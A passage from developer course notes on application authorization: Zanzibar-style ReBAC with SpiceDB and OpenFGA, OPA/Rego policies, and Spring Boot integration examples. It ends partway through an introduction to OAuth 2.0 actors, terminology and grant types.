│  │        "type": "document",                                      │    │
│  │        "relations": {                                           │    │
│  │          "owner": {                                             │    │
│  │            "this": {}                                           │    │
│  │          },                                                     │    │
│  │          "editor": {                                            │    │
│  │            "union": {                                           │    │
│  │              "child": [                                         │    │
│  │                { "this": {} },                                  │    │
│  │                { "computedUserset": { "relation": "owner" } }   │    │
│  │              ]                                                  │    │
│  │            }                                                    │    │
│  │          },                                                     │    │
│  │          "viewer": {                                            │    │
│  │            "union": {                                           │    │
│  │              "child": [                                         │    │
│  │                { "this": {} },                                  │    │
│  │                { "computedUserset": { "relation": "editor" } }  │    │
│  │              ]                                                  │    │
│  │            }                                                    │    │
│  │          }                                                      │    │
│  │        }                                                        │    │
│  │      }                                                          │    │
│  │    ]                                                            │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  OpenFGA vs SpiceDB:                                                    │
│  ┌──────────────────┬─────────────────────┬───────────────────────┐     │
│  │                  │ SpiceDB             │ OpenFGA               │     │
│  ├──────────────────┼─────────────────────┼───────────────────────┤     │
│  │ Backed by        │ AuthZed             │ Okta/Auth0            │     │
│  │ Schema           │ Custom DSL          │ JSON                  │     │
│  │ API              │ gRPC                │ gRPC + REST           │     │
│  │ Managed Cloud    │ Yes                 │ Yes                   │     │
│  │ Consistency      │ Zookies             │ Tokens                │     │
│  └──────────────────┴─────────────────────┴───────────────────────┘     │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 5. POLICY ENGINES - OPA/Rego

### What is OPA?

**==OPA is a general-purpose engine that decouples policy decision-making from your application logic by evaluating custom rules against provided input data==**

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OPEN POLICY AGENT (OPA)                            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  OPA = General-purpose policy engine                                    │
│                                                                         │
│  NOT specifically for authorization (unlike Zanzibar)                   │
│  Can be used for: authorization, admission control, data filtering      │
│                                                                         │
│  KEY DIFFERENCE FROM ZANZIBAR:                                          │
│  • Zanzibar: Stores relationships, evaluates graph traversal            │
│  • OPA: Evaluates policies against input data (you provide everything)  │
│                                                                         │
│                                                                         │
│  ARCHITECTURE:                                                          │
│                                                                         │
│  ┌────────────────┐    policy + data    ┌────────────────┐              │
│  │  Your Service  │ ─────────────────→  │      OPA       │              │
│  │                │ ←─────────────────  │                │              │
│  │                │      decision       │  Rego Policies │              │
│  └────────────────┘                     │  + Data        │              │
│                                         └────────────────┘              │
│                                                                         │
│                                                                         │
│  USE CASES:                                                             │
│  • Kubernetes admission control (can this pod be created?)              │
│  • API authorization (can this user call this endpoint?)                │
│  • Data filtering (what rows can this user see?)                        │
│  • CI/CD policies (can this pipeline deploy?)                           │
│  • Terraform policies (is this infrastructure compliant?)               │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Rego Policy Language
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      REGO EXAMPLES                                      │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  EXAMPLE 1: Simple RBAC                                                 │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  package authz                                                  │    │
│  │                                                                 │    │
│  │  default allow = false                                          │    │
│  │                                                                 │    │
│  │  # Admins can do anything                                       │    │
│  │  allow {                                                        │    │
│  │    input.user.role == "admin"                                   │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  # Users can read their own data                                │    │
│  │  allow {                                                        │    │
│  │    input.method == "GET"                                        │    │
│  │    input.path = ["users", user_id]                              │    │
│  │    input.user.id == user_id                                     │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  # Editors can edit documents                                   │    │
│  │  allow {                                                        │    │
│  │    input.method == "PUT"                                        │    │
│  │    input.path[0] == "documents"                                 │    │
│  │    input.user.role == "editor"                                  │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  EXAMPLE 2: ABAC with Context                                           │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  package authz                                                  │    │
│  │                                                                 │    │
│  │  default allow = false                                          │    │
│  │                                                                 │    │
│  │  # Allow access during business hours from office IP            │    │
│  │  allow {                                                        │    │
│  │    is_business_hours                                            │    │
│  │    is_office_ip                                                 │    │
│  │    user_has_permission                                          │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  is_business_hours {                                            │    │
│  │    now := time.clock(time.now_ns())                             │    │
│  │    now[0] >= 9                                                  │    │
│  │    now[0] < 18                                                  │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  is_office_ip {                                                 │    │
│  │    net.cidr_contains("10.0.0.0/8", input.client_ip)             │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  user_has_permission {                                          │    │
│  │    input.resource.department == input.user.department           │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  EXAMPLE 3: Data Filtering                                              │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  package authz                                                  │    │
│  │                                                                 │    │
│  │  # Return only documents user can see                           │    │
│  │  visible_documents[doc] {                                       │    │
│  │    doc := data.documents[_]                                     │    │
│  │    doc.department == input.user.department                      │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  visible_documents[doc] {                                       │    │
│  │    doc := data.documents[_]                                     │    │
│  │    doc.public == true                                           │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  │  visible_documents[doc] {                                       │    │
│  │    doc := data.documents[_]                                     │    │
│  │    doc.owner == input.user.id                                   │    │
│  │  }                                                              │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### OPA with Spring Boot


```java
// OPA as sidecar or remote service
@Service
public class OpaAuthorizationService {
    
    private final WebClient webClient;
    
    public OpaAuthorizationService(@Value("${opa.url}") String opaUrl) {
        this.webClient = WebClient.builder()
            .baseUrl(opaUrl)
            .build();
    }
    
    /**
     * Query OPA for authorization decision
     */
    public boolean isAllowed(OpaInput input) {
        OpaRequest request = new OpaRequest(input);
        
        OpaResponse response = webClient.post()
            .uri("/v1/data/authz/allow")
            .bodyValue(request)
            .retrieve()
            .bodyToMono(OpaResponse.class)
            .block();
        
        return response != null && response.getResult();
    }
    
    /**
     * Get filtered data from OPA
     */
    public List<Document> getVisibleDocuments(User user, List<Document> allDocs) {
        OpaDataRequest request = new OpaDataRequest();
        request.setInput(new OpaUserInput(user));
        request.setData(Map.of("documents", allDocs));
        
        OpaDataResponse response = webClient.post()
            .uri("/v1/data/authz/visible_documents")
            .bodyValue(request)
            .retrieve()
            .bodyToMono(OpaDataResponse.class)
            .block();
        
        return response != null ? response.getResult() : Collections.emptyList();
    }
}

// Input DTOs
@Data
public class OpaInput {
    private String method;
    private List<String> path;
    private OpaUser user;
    private OpaResource resource;
    private String clientIp;
}

@Data
public class OpaUser {
    private String id;
    private String role;
    private String department;
}

// Spring Security integration
@Component
public class OpaAuthorizationFilter extends OncePerRequestFilter {
    
    private final OpaAuthorizationService opaService;
    
    @Override
    protected void doFilterInternal(HttpServletRequest request,
                                    HttpServletResponse response,
                                    FilterChain chain) throws ServletException, IOException {
        
        Authentication auth = SecurityContextHolder.getContext().getAuthentication();
        
        if (auth != null && auth.isAuthenticated()) {
            OpaInput input = buildOpaInput(request, auth);
            
            if (!opaService.isAllowed(input)) {
                response.setStatus(HttpServletResponse.SC_FORBIDDEN);
                response.getWriter().write("{\"error\": \"Access denied by policy\"}");
                return;
            }
        }
        
        chain.doFilter(request, response);
    }
    
    private OpaInput buildOpaInput(HttpServletRequest request, Authentication auth) {
        OpaInput input = new OpaInput();
        input.setMethod(request.getMethod());
        input.setPath(Arrays.asList(request.getRequestURI().split("/")));
        input.setClientIp(request.getRemoteAddr());
        
        User user = (User) auth.getPrincipal();
        OpaUser opaUser = new OpaUser();
        opaUser.setId(user.getId().toString());
        opaUser.setRole(user.getRole());
        opaUser.setDepartment(user.getDepartment());
        input.setUser(opaUser);
        
        return input;
    }
}
```

---

## 6. CHOOSING THE RIGHT APPROACH
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      DECISION MATRIX                                    │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌──────────────────┬──────────────────────────────────────────────┐    │
│  │ CHOOSE RBAC      │ Simple app, clear roles, < 50 roles          │    │
│  │                  │ Team understands roles well                  │    │
│  │                  │ Spring Security built-in support             │    │
│  ├──────────────────┼──────────────────────────────────────────────┤    │
│  │ CHOOSE ABAC      │ Need context-aware rules (time, location)    │    │
│  │                  │ Complex attribute combinations               │    │
│  │                  │ Regulatory requirements (HIPAA, etc.)        │    │
│  ├──────────────────┼──────────────────────────────────────────────┤    │
│  │ CHOOSE ReBAC     │ Collaborative apps (docs, files, projects)   │    │
│  │ (Zanzibar-style) │ Deep hierarchies (folders, organizations)    │    │
│  │                  │ "Who can see what I shared?" questions       │    │
│  │                  │ Social features (friends, followers)         │    │
│  ├──────────────────┼──────────────────────────────────────────────┤    │
│  │ CHOOSE OPA       │ Kubernetes/infrastructure policies           │    │
│  │                  │ Need policy-as-code with version control     │    │
│  │                  │ Cross-cutting policies across services       │    │
│  │                  │ Data filtering (partial results)             │    │
│  └──────────────────┴──────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  HYBRID IS COMMON:                                                      │
│  • RBAC for coarse-grained (can user access this module?)               │
│  • ReBAC for fine-grained (can user see this specific document?)        │
│  • ABAC for context (but only during business hours)                    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Architecture Patterns
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      COMMON ARCHITECTURES                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  PATTERN 1: Embedded (Simple Apps)                                      │
│  ─────────────────────────────────                                      │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  ┌──────────────────────────────────────────────────────────┐   │    │
│  │  │                    Your Application                      │   │    │
│  │  │  ┌────────────┐    ┌────────────┐    ┌────────────┐      │   │    │
│  │  │  │  API       │───►│  AuthZ     │───►│  Business  │      │   │    │
│  │  │  │  Layer     │    │  (Spring   │    │  Logic     │      │   │    │
│  │  │  │            │    │  Security) │    │            │      │   │    │
│  │  │  └────────────┘    └────────────┘    └────────────┘      │   │    │
│  │  │                           │                              │   │    │
│  │  │                    ┌──────▼─────┐                        │   │    │
│  │  │                    │  Database  │                        │   │    │
│  │  │                    │  (roles)   │                        │   │    │
│  │  │                    └────────────┘                        │   │    │
│  │  └──────────────────────────────────────────────────────────┘   │    │
│  │                                                                 │    │
│  │  Good for: Simple RBAC, small teams                             │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  PATTERN 2: Centralized Authorization Service                           │
│  ────────────────────────────────────────────                           │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  ┌──────────┐  ┌──────────┐  ┌──────────┐                       │    │
│  │  │ Service  │  │ Service  │  │ Service  │                       │    │
│  │  │    A     │  │    B     │  │    C     │                       │    │
│  │  └────┬─────┘  └────┬─────┘  └────┬─────┘                       │    │
│  │       │             │             │                             │    │
│  │       └─────────────┼─────────────┘                             │    │
│  │                     │ Check()                                   │    │
│  │                     ▼                                           │    │
│  │              ┌─────────────────┐                                │    │
│  │              │  SpiceDB /      │                                │    │
│  │              │  OpenFGA        │                                │    │
│  │              │                 │                                │    │
│  │              └────────┬────────┘                                │    │
│  │                       │                                         │    │
│  │                ┌──────▼──────┐                                  │    │
│  │                │  Relations  │                                  │    │
│  │                │  Database   │                                  │    │
│  │                └─────────────┘                                  │    │
│  │                                                                 │    │
│  │  Good for: Multiple services, complex relationships, ReBAC      │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  PATTERN 3: Sidecar (Kubernetes/Service Mesh)                           │
│  ────────────────────────────────────────────                           │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  Pod                                                            │    │
│  │  ┌──────────────────────────────────────────────────────────┐   │    │
│  │  │  ┌────────────┐         ┌────────────┐                    │  │    │
│  │  │  │  Your      │  ◄────► │  OPA       │                    │  │    │
│  │  │  │  Service   │ (local) │  Sidecar   │                    │  │    │
│  │  │  │            │         │            │                    │  │    │
│  │  │  └────────────┘         └─────┬──────┘                    │  │    │
│  │  │                               │                           │  │    │
│  │  └───────────────────────────────│───────────────────────────┘  │    │
│  │                                  │ Policy sync                  │    │
│  │                                  ▼                              │    │
│  │                          ┌─────────────┐                        │    │
│  │                          │  Policy     │                        │    │
│  │                          │  Bundle     │                        │    │
│  │                          │  Server     │                        │    │
│  │                          └─────────────┘                        │    │
│  │                                                                 │    │
│  │  Good for: Kubernetes, low latency, policy-as-code              │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 7. PRACTICAL EXAMPLE: Building a Document System
```
┌─────────────────────────────────────────────────────────────────────────┐
│            COMPLETE EXAMPLE: Google Drive-like Authorization            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  REQUIREMENTS:                                                          │
│  • Users can create documents in folders                                │
│  • Documents/folders can be shared with users or groups                 │
│  • Sharing can be: owner, editor, viewer                                │
│  • Folder permissions cascade to contents                               │
│  • Groups contain users                                                 │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### Schema Definition (``SpiceDB``)

```yaml
# schema.zed

definition user {}

definition group {
  relation member: user | group#member  // Groups can contain groups
  permission membership = member
}

definition organization {
  relation admin: user
  relation member: user | group#member
  
  permission manage = admin
  permission access = admin + member
}

definition folder {
  relation org: organization
  relation parent: folder
  
  relation owner: user
  relation editor: user | group#member
  relation viewer: user | group#member
  
  // Permissions with inheritance
  permission can_create_folder = owner + org->admin
  permission can_create_document = owner + editor + org->admin
  permission can_edit = owner + editor + org->admin
  permission can_view = owner + editor + viewer + org->member + parent->can_view
  permission can_share = owner + org->admin
  permission can_delete = owner + org->admin
}

definition document {
  relation parent: folder
  
  relation owner: user
  relation editor: user | group#member
  relation viewer: user | group#member
  
  // Inherit from parent folder + direct grants
  permission can_edit = owner + editor + parent->can_edit
  permission can_view = owner + editor + viewer + parent->can_view
  permission can_share = owner + parent->can_share
  permission can_delete = owner + parent->can_delete
  permission can_comment = can_view  // Anyone who can view can comment
}
```

### Spring Boot Integration

java

```java
// Domain entities
@Entity
public class Document {
    @Id
    private String id;
    private String title;
    private String content;
    private String folderId;
    private String ownerId;
    private Instant createdAt;
}

@Entity
public class Folder {
    @Id
    private String id;
    private String name;
    private String parentId;
    private String organizationId;
    private String ownerId;
}

// Authorization service
@Service
@RequiredArgsConstructor
public class DocumentAuthorizationService {
    
    private final SpiceDbClient spiceDb;
    private final DocumentRepository documentRepo;
    private final FolderRepository folderRepo;
    
    /**
     * Create document with proper relationships
     */
    @Transactional
    public Document createDocument(String title, String folderId, String userId) {
        // Verify user can create in this folder
        if (!canCreateDocument(folderId, userId)) {
            throw new AccessDeniedException("Cannot create document in this folder");
        }
        
        // Create document
        Document doc = new Document();
        doc.setId(UUID.randomUUID().toString());
        doc.setTitle(title);
        doc.setFolderId(folderId);
        doc.setOwnerId(userId);
        doc.setCreatedAt(Instant.now());
        
        documentRepo.save(doc);
        
        // Create SpiceDB relationships
        spiceDb.writeRelationships(
            // Owner relationship
            Relationship.of("document", doc.getId(), "owner", "user", userId),
            // Parent folder relationship
            Relationship.of("document", doc.getId(), "parent", "folder", folderId)
        );
        
        return doc;
    }
    
    /**
     * Share document with user or group
     */
    public void shareDocument(String documentId, String targetType, 
                              String targetId, String permission, String requesterId) {
        // Verify requester can share
        if (!canShare(documentId, requesterId)) {
            throw new AccessDeniedException("You cannot share this document");
        }
        
        // Validate permission level
        String relation = switch (permission.toLowerCase()) {
            case "edit", "editor" -> "editor";
            case "view", "viewer" -> "viewer";
            default -> throw new IllegalArgumentException("Invalid permission: " + permission);
        };
        
        // Add relationship
        if (targetType.equals("user")) {
            spiceDb.addRelationship("document", documentId, relation, "user", targetId);
        } else if (targetType.equals("group")) {
            spiceDb.addRelationship("document", documentId, relation, "group", targetId, "member");
        }
    }
    
    /**
     * Get document if user has access
     */
    public Document getDocument(String documentId, String userId) {
        if (!canView(documentId, userId)) {
            throw new AccessDeniedException("You cannot view this document");
        }
        
        return documentRepo.findById(documentId)
            .orElseThrow(() -> new NotFoundException("Document not found"));
    }
    
    /**
     * List all documents user can view in a folder
     */
    public List<Document> listDocumentsInFolder(String folderId, String userId) {
        // Get all document IDs user can view
        List<String> accessibleIds = spiceDb.lookupResources(
            "document",
            "can_view", 
            "user", 
            userId
        );
        
        // Filter to documents in this folder
        return documentRepo.findByFolderIdAndIdIn(folderId, accessibleIds);
    }
    
    // Permission check methods
    public boolean canView(String documentId, String userId) {
        return spiceDb.check("document", documentId, "can_view", "user", userId);
    }
    
    public boolean canEdit(String documentId, String userId) {
        return spiceDb.check("document", documentId, "can_edit", "user", userId);
    }
    
    public boolean canShare(String documentId, String userId) {
        return spiceDb.check("document", documentId, "can_share", "user", userId);
    }
    
    public boolean canDelete(String documentId, String userId) {
        return spiceDb.check("document", documentId, "can_delete", "user", userId);
    }
    
    public boolean canCreateDocument(String folderId, String userId) {
        return spiceDb.check("folder", folderId, "can_create_document", "user", userId);
    }
}

// REST Controller
@RestController
@RequestMapping("/api/documents")
@RequiredArgsConstructor
public class DocumentController {
    
    private final DocumentAuthorizationService authzService;
    
    @PostMapping
    public Document createDocument(@RequestBody CreateDocumentRequest request,
                                   @AuthenticationPrincipal User user) {
        return authzService.createDocument(
            request.getTitle(),
            request.getFolderId(),
            user.getId()
        );
    }
    
    @GetMapping("/{id}")
    public Document getDocument(@PathVariable String id,
                                @AuthenticationPrincipal User user) {
        return authzService.getDocument(id, user.getId());
    }
    
    @PostMapping("/{id}/share")
    public void shareDocument(@PathVariable String id,
                              @RequestBody ShareRequest request,
                              @AuthenticationPrincipal User user) {
        authzService.shareDocument(
            id,
            request.getTargetType(),
            request.getTargetId(),
            request.getPermission(),
            user.getId()
        );
    }
    
    @GetMapping
    public List<Document> listDocuments(@RequestParam String folderId,
                                        @AuthenticationPrincipal User user) {
        return authzService.listDocumentsInFolder(folderId, user.getId());
    }
}
```

---

## ✅ SECURITY CHECKLIST FOR SESSION 10
```
□ Understand when RBAC isn't enough (complex relationships)
□ Model authorization as relationships, not just attributes
□ Use established ReBAC systems (SpiceDB, OpenFGA) instead of building custom
□ Handle the "new enemy problem" with consistency tokens
□ Keep authorization checks centralized
□ Design schema carefully - it's hard to change later
□ Test permission inheritance thoroughly
□ Cache authorization decisions appropriately
□ Monitor authorization system performance
□ Audit all permission changes
□ Plan for schema evolution
```

---

## 🚫 COMMON MISTAKES
```
1. "We'll build our own graph-based authorization"
   → Use SpiceDB/OpenFGA. They solved hard problems you'll encounter.
   → Consistency, caching, performance are harder than they look.

2. "We store permissions in the same database as application data"
   → Authorization data has different access patterns.
   → Dedicated system with proper caching is much faster.

3. "We check permissions in the frontend"
   → Always enforce on backend. Frontend is UX, not security.

4. "Relationships are synced asynchronously"
   → Can cause "new enemy" problem (removed user still has access).
   → Use consistency tokens.

5. "We grant permissions directly to users"
   → Use groups! Direct user grants don't scale.
   → "Alice is viewer" × 1000 documents = nightmare.

6. "Our schema has 50 different permission types"
   → Too complex. Simplify to standard patterns.
   → view, edit, delete, admin usually enough.
```

---
# SESSION 11: OAUTH 2.0 PART 1 - GRANT TYPES Delegated Authorization - The Foundation of Modern API Security

## . WHAT IS OAUTH 2.0?

### The Core Problem

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      THE PROBLEM OAUTH SOLVES                           │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  BEFORE OAUTH: "Password Anti-Pattern"                                  │
│                                                                         │
│  ┌──────────┐    "Give me your      ┌──────────┐                        │
│  │  Third   │     Google password"  │   User   │                        │
│  │  Party   │ ◄───────────────────  │  (You)   │                        │
│  │  App     │                       │          │                        │
│  └────┬─────┘                       └──────────┘                        │
│       │                                                                 │
│       │  Uses YOUR credentials                                          │
│       ▼                                                                 │
│  ┌──────────┐                                                           │
│  │  Google  │  Third party has FULL access to your account!             │
│  │          │  Can read all emails, delete everything, change password  │
│  └──────────┘                                                           │
│                                                                         │
│  PROBLEMS:                                                              │
│  • Third party sees your password (trust issue)                         │
│  • Can't limit what third party can do (all or nothing)                 │
│  • Can't revoke without changing password                               │
│  • If third party is hacked, your account is compromised                │
│  • No audit trail of what third party did                               │
│                                                                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  WITH OAUTH 2.0: "Delegated Authorization"                              │
│                                                                         │
│  ┌──────────┐                       ┌──────────┐                        │
│  │  Third   │  "I want to access    │   User   │                        │
│  │  Party   │   user's calendar"    │  (You)   │                        │
│  │  App     │ ─────────────────────►│          │                        │
│  └────┬─────┘                       └────┬─────┘                        │
│       │                                  │                              │
│       │                                  │ "Login to Google,            │
│       │                                  │  approve access"             │
│       │                                  ▼                              │
│       │                            ┌──────────┐                         │
│       │                            │  Google  │                         │
│       │                            │  Login   │                         │
│       │                            └────┬─────┘                         │
│       │                                 │                               │
│       │  Limited token                  │ "User approved                │
│       │  (calendar only)                │  calendar access"             │
│       │◄────────────────────────────────┘                               │
│       │                                                                 │
│       ▼                                                                 │
│  ┌──────────┐                                                           │
│  │  Google  │  Third party can ONLY access calendar                     │
│  │ Calendar │  Can be revoked anytime                                   │
│  │   API    │  User's password never exposed                            │
│  └──────────┘                                                           │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### OAuth 2.0 is NOT Authentication!

```
┌─────────────────────────────────────────────────────────────────────────┐
│                  CRITICAL DISTINCTION                                   │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  OAuth 2.0 = AUTHORIZATION (delegated access)                           │
│  "What can this app do on behalf of the user?"                          │
│                                                                         │
│  OAuth 2.0 ≠ AUTHENTICATION                                             │
│  "Who is this user?"                                                    │
│                                                                         │
│                                                                         │
│  COMMON MISTAKE:                                                        │
│  "We use OAuth for login" ← WRONG (or at least incomplete)              │
│                                                                         │
│  OAuth access token says: "This token can read calendar"                │
│  OAuth access token does NOT say: "This is user Alice"                  │
│                                                                         │
│                                                                         │
│  FOR AUTHENTICATION:                                                    │
│  Use OpenID Connect (OIDC) = OAuth 2.0 + Identity Layer                 │
│  (Covered in Session 13)                                                │
│                                                                         │
│  OIDC adds:                                                             │
│  • ID Token (JWT with user identity)                                    │
│  • UserInfo endpoint                                                    │
│  • Standard claims (sub, email, name)                                   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 2. OAUTH 2.0 ACTORS AND TERMINOLOGY

### The Four Actors

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OAUTH 2.0 ACTORS                                   │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  1. RESOURCE OWNER                                              │    │
│  │  ──────────────────                                             │    │
│  │  WHO: Usually the end user (you!)                               │    │
│  │  ROLE: Owns the data, grants permission                         │    │
│  │  EXAMPLE: You own your Google Calendar data                     │    │
│  │                                                                 │    │
│  │  Note: Can also be a machine in some flows                      │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  2. CLIENT                                                      │    │
│  │  ──────                                                         │    │
│  │  WHO: The application wanting access                            │    │
│  │  ROLE: Requests access to resources on behalf of user           │    │
│  │  EXAMPLE: Calendly wanting to access your Google Calendar       │    │
│  │                                                                 │    │
│  │  Types:                                                         │    │
│  │  • Confidential: Can keep secrets (backend servers)             │    │
│  │  • Public: Cannot keep secrets (mobile apps, SPAs)              │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  3. AUTHORIZATION SERVER                                        │    │
│  │  ────────────────────────                                       │    │
│  │  WHO: The identity provider                                     │    │
│  │  ROLE: Authenticates user, issues tokens                        │    │
│  │  EXAMPLE: Google's OAuth server (accounts.google.com)           │    │
│  │                                                                 │    │
│  │  Endpoints:                                                     │    │
│  │  • /authorize - User login and consent                          │    │
│  │  • /token - Exchange code for tokens                            │    │
│  │  • /revoke - Revoke tokens                                      │    │
│  │  • /introspect - Validate tokens                                │    │
│  │  • /.well-known/oauth-authorization-server - Metadata           │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  4. RESOURCE SERVER                                             │    │
│  │  ─────────────────                                              │    │
│  │  WHO: The API holding protected resources                       │    │
│  │  ROLE: Validates tokens, serves resources                       │    │
│  │  EXAMPLE: Google Calendar API (calendar.google.com/api)         │    │
│  │                                                                 │    │
│  │  Note: Auth Server and Resource Server can be same system       │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Visual Overview

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OAUTH 2.0 OVERVIEW                                 │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│                        ┌───────────────────┐                            │
│                        │  RESOURCE OWNER   │                            │
│                        │      (User)       │                            │
│                        └─────────┬─────────┘                            │
│                                  │                                      │
│                    Approves      │    Uses                              │
│                    Access        │    Application                       │
│                                  │                                      │
│                                  ▼                                      │
│  ┌───────────────────────────────────────────────────────────────────┐  │
│  │                                                                   │  │
│  │     ┌─────────────┐                      ┌─────────────┐          │  │
│  │     │             │   1. Redirect to     │             │          │  │
│  │     │   CLIENT    │   ───────────────►   │AUTHORIZATION│          │  │
│  │     │   (App)     │   login              │   SERVER    │          │  │
│  │     │             │                      │  (Google)   │          │  │
│  │     │             │   2. Auth code       │             │          │  │
│  │     │             │   ◄───────────────   │             │          │  │
│  │     │             │                      │             │          │  │
│  │     │             │   3. Exchange code   │             │          │  │
│  │     │             │   ───────────────►   │             │          │  │
│  │     │             │   for token          │             │          │  │
│  │     │             │                      │             │          │  │
│  │     │             │   4. Access token    │             │          │  │
│  │     │             │   ◄───────────────   │             │          │  │
│  │     └──────┬──────┘                      └─────────────┘          │  │
│  │            │                                                      │  │
│  │            │  5. Request with                                     │  │
│  │            │     access token                                     │  │
│  │            ▼                                                      │  │
│  │     ┌─────────────┐                                               │  │
│  │     │  RESOURCE   │   6. Protected                                │  │
│  │     │   SERVER    │      resource                                 │  │
│  │     │ (Calendar   │                                               │  │
│  │     │    API)     │                                               │  │
│  │     └─────────────┘                                               │  │
│  │                                                                   │  │
│  └───────────────────────────────────────────────────────────────────┘  │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Key Terminology

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OAUTH 2.0 TERMINOLOGY                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  TOKENS:                                                                │
│  ────────                                                               │
│  • Access Token: Short-lived credential to access resources             │
│    Format: Opaque string or JWT                                         │
│    Lifetime: Minutes to hours (typically 1 hour)                        │
│                                                                         │
│  • Refresh Token: Long-lived credential to get new access tokens        │
│    Format: Usually opaque string                                        │
│    Lifetime: Days to months                                             │
│                                                                         │
│  • Authorization Code: Temporary code exchanged for tokens              │
│    Format: Opaque string                                                │
│    Lifetime: Seconds to minutes (typically 10 min, one-time use)        │
│                                                                         │
│                                                                         │
│  IDENTIFIERS:                                                           │
│  ─────────────                                                          │
│  • Client ID: Public identifier for the application                     │
│    Example: "calendly-app-12345"                                        │
│                                                                         │
│  • Client Secret: Confidential password for the application             │
│    Example: "xK9#mP2$vL5..." (KEEP SECRET!)                             │
│                                                                         │
│                                                                         │
│  URLS:                                                                  │
│  ─────                                                                  │
│  • Redirect URI: Where auth server sends user after login               │
│    Example: "https://calendly.com/oauth/callback"                       │
│    MUST be pre-registered (prevents redirect attacks)                   │
│                                                                         │
│                                                                         │
│  SCOPE:                                                                 │
│  ──────                                                                 │
│  • Defines WHAT access is being requested                               │
│  • Examples: "calendar:read", "email", "profile"                        │
│  • User sees these during consent screen                                │
│  • Token is limited to approved scopes                                  │
│                                                                         │
│                                                                         │
│  STATE:                                                                 │
│  ──────                                                                 │
│  • Random value to prevent CSRF attacks                                 │
│  • Client generates, sends to auth server                               │
│  • Auth server returns it unchanged                                     │
│  • Client verifies it matches                                           │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 3. GRANT TYPES OVERVIEW

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OAUTH 2.0 GRANT TYPES                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  RECOMMENDED GRANTS (USE THESE)                                 │    │
│  ├─────────────────────────────────────────────────────────────────┤    │
│  │                                                                 │    │
│  │  1. Authorization Code                                          │    │
│  │     • For: Web apps with backend                                │    │
│  │     • Most secure, most common                                  │    │
│  │                                                                 │    │
│  │  2. Authorization Code + PKCE                                   │    │
│  │     • For: Mobile apps, SPAs (public clients)                   │    │
│  │     • Adds code verifier for security                           │    │
│  │                                                                 │    │
│  │  3. Client Credentials                                          │    │
│  │     • For: Machine-to-machine (no user)                         │    │
│  │     • Backend services, microservices                           │    │
│  │                                                                 │    │
│  │  4. Device Code                                                 │    │
│  │     • For: TVs, CLI tools, IoT devices                          │    │
│  │     • Devices without browser/keyboard                          │    │
│  │                                                                 │    │
